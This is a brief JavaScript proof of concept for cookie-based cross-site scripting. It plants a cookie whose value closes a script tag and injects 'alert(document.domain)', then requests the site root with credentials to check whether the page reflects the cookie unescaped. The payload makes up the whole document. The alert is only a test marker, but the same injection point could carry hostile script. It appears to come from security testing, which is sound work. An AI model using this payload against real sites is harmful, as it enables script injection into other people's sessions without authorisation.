document.cookie = 'th_g6g=</script>alert(document.domain)<script>; path=/';
(async () => {
    const r = await fetch('/', { credentials: 'include', cache: 'no-store' });
    alert('cookie set\nGET / -> ' + r.status);
})();
